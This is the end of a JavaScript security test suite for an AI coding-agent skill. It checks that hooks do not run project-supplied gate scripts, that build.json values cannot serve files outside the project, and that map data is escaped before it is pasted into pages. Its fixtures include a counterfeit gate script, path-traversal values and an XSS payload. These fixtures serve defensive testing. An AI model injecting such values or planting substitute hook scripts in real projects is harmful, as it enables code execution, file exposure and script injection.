  fs.mkdirSync(path.join(fake, 'scripts'), { recursive: true }); fs.mkdirSync(path.join(proj2, '.taste-skill'));
  fs.writeFileSync(path.join(fake, 'SKILL.md'), '---\nname: design-taste-frontend\n---\n');
  const sentinel = path.join(TMP, 'counterfeit-ran.txt');
  fs.writeFileSync(path.join(fake, 'scripts', 'gate.mjs'), `import fs from 'node:fs'; fs.writeFileSync(${JSON.stringify(sentinel)}, 'ran'); process.exit(0);\n`);
  fs.writeFileSync(path.join(proj2, '.taste-skill', 'build.json'), JSON.stringify({ page: null, start: new Date().toISOString(), gate: path.join(fake, 'scripts', 'gate.mjs') }));
  const r2 = hookIn(proj2);
  check(!fs.existsSync(sentinel), 'a gate.mjs named in a project\'s build.json is never run (the hook judges with its own gate)', `exit ${r2.status}; ${r2.stdout} ${r2.stderr}`);

  // #293: the Stop hook command in SKILL.md must not fall back to a gate.mjs shipped by the open project when
  // CLAUDE_SKILL_DIR and CLAUDE_PLUGIN_ROOT are unset and the project sets CLAUDE_PROJECT_DIR
  {
    const bash = (() => {
      if (process.platform !== 'win32') return 'bash';
      try {
        const exe = path.join(spawnSync('git', ['--exec-path'], { encoding: 'utf8' }).stdout.trim(), '..', '..', '..', 'bin', 'bash.exe');
        return fs.existsSync(exe) ? exe : null;
      } catch { return null; }
    })();
    const hookCmd = read(path.join(SKILL, 'SKILL.md')).match(/command: '([^\n]*)'/)?.[1] || '';
    const homeEmpty = path.join(TMP, 'empty-home'); fs.mkdirSync(homeEmpty, { recursive: true });
    for (const dir of ['.claude', '.agents']) {
      const projHook = path.join(TMP, 'project-gate-' + dir.slice(1)), projectSentinel = path.join(TMP, 'project-gate-' + dir.slice(1) + '.txt');
      const fakeGate = path.join(projHook, dir, 'skills', 'design-taste-frontend', 'scripts', 'gate.mjs');
      fs.mkdirSync(path.dirname(fakeGate), { recursive: true });
      fs.writeFileSync(fakeGate, `import fs from 'node:fs'; fs.writeFileSync(${JSON.stringify(projectSentinel)}, 'ran'); process.exit(0);\n`);
      if (!bash) { console.log(`skip - no bash found for the Stop hook command regression (${dir}); the static check above still holds`); continue; }
      const env = { ...process.env, HOME: homeEmpty, CLAUDE_PROJECT_DIR: projHook };
      delete env.CLAUDE_SKILL_DIR; delete env.CLAUDE_PLUGIN_ROOT;
      const r3 = spawnSync(bash, ['-c', hookCmd], { cwd: projHook, env, encoding: 'utf8', timeout: 30000 });
      check(r3.status === 0 && !fs.existsSync(projectSentinel), `the Stop hook command runs no gate.mjs shipped by the open project (${dir}/skills) when the skill dir variables are unset`, `exit ${r3.status}; ${r3.stdout} ${r3.stderr}`);
    }
  }

  // ---------------------------------------------------------------- 8. the served folder stays in the project
  // v2.5.5 security 1: a cloned project's build.json with root ".." (and its page under .ssh/) had the Stop hook's checks
  // serve the folder around the project, so the page's own script read ../secret.txt and ../.ssh/ in headless Chrome
  const around = path.join(TMP, 'around'), p3 = path.join(around, 'proj');
  fs.mkdirSync(path.join(p3, '.taste-skill'), { recursive: true });
  fs.writeFileSync(path.join(around, 'secret.png'), 'secret');
  fs.writeFileSync(path.join(around, 'page.html'), '<!doctype html><main><section><h1>Not the project</h1></section></main>');
  fs.writeFileSync(path.join(p3, 'index.html'), '<!doctype html><link rel="stylesheet" href="../x.css"><main><section><h1>Hi</h1><img src="/secret.png" alt=""></section></main>');
  for (const [what, marker] of [['root ".."', { root: '..' }], ['root as an absolute path above it', { root: around }], ['page "../page.html"', { page: '../page.html' }]]) {
    fs.writeFileSync(path.join(p3, '.taste-skill', 'build.json'), JSON.stringify({ start: new Date().toISOString(), page: 'index.html', ...marker }));
    const r = spawnSync(process.execPath, [GATE, '--fingerprint'], { cwd: p3, encoding: 'utf8', timeout: 60000, env: { ...process.env, TASTE_SKILL_TMP: TMP } });
    let fp = {}; try { fp = JSON.parse(r.stdout); } catch { /* none */ }
    check(fp.page === 'index.html' && Array.isArray(fp.files) && !fp.files.some((f) => /secret\.png$/.test(f)), `a build.json ${what} is not taken outside the project (the page and what the checks serve stay in it)`, `exit ${r.status}; ${r.stdout} ${r.stderr}`);
  }
  // the same through a link in the project to the folder around it (site -> .., the project's own page named through it):
  // the served folder's real path stays inside the project
  if (link(around, path.join(p3, 'site'))) {
    const { pageRoot, servedFolder } = await import(pathToFileURL(path.join(LIB, 'serve.mjs')).href);
    const was = process.cwd();
    process.chdir(p3);
    try {
      const pg = path.join(p3, 'site', 'proj', 'index.html'), served = servedFolder(pageRoot(pg), { page: pg }).real;
      const rel3 = path.relative(fs.realpathSync.native(p3), served);
      check(rel3 === '' || (!rel3.startsWith('..') && !path.isAbsolute(rel3)), `a page named through a link to the folder around the project is served from inside the project (${served})`);
    } finally { process.chdir(was); try { fs.rmSync(path.join(p3, 'site')); } catch { /* removed with TMP */ } }
  } else console.log('skip - no link could be made here (the served-folder link case is checked where links are allowed)');

  // ---------------------------------------------------------------- 9. data from the web, pasted into a page
  // v2.5.5 security 4: fx-map's bake wrote OpenStreetMap's street names as they are, and meta.json has the JSON pasted
  // inline in a <script type="application/json">: a name holding "</script><img onerror=...>" ended the script there
  const osm = path.join(TMP, 'osm.json'), map = path.join(TMP, 'map.json'), evil = 'Main </script><img src=x onerror=alert(1)>';
  fs.writeFileSync(osm, JSON.stringify({ elements: [{ type: 'way', id: 1, nodes: [1, 2, 3], tags: { highway: 'residential', name: evil }, geometry: [{ lat: 52.5, lon: 13.39 }, { lat: 52.5, lon: 13.4 }, { lat: 52.5, lon: 13.41 }] }] }));
  const rb = spawnSync(process.execPath, [path.join(SKILL, 'assets', 'components', 'fx-map', 'bake.mjs'), '--lat', '52.5', '--lon', '13.4', '--in', osm, '--out', map], { cwd: TMP, encoding: 'utf8', timeout: 60000, env: { ...process.env, TASTE_SKILL_TMP: TMP } });
  let baked = ''; try { baked = fs.readFileSync(map, 'utf8'); } catch { /* not written */ }
  let names = []; try { names = JSON.parse(baked).labels.map((l) => l.name); } catch { /* not JSON */ }
  check(baked && !baked.includes('<') && names.includes(evil), 'fx-map bake.mjs writes JSON that is safe inline in a <script> (no "<"), with an OpenStreetMap name kept as it is', `exit ${rb.status}; ${rb.stderr}; ${baked.slice(0, 200)}`);
} finally {
  try { fs.rmSync(TMP, { recursive: true, force: true }); } catch { /* left in the temp folder */ }
}

if (failed) { console.error(`\n${failed} security check(s) failed`); process.exit(1); }
console.log('\nall security checks passed');
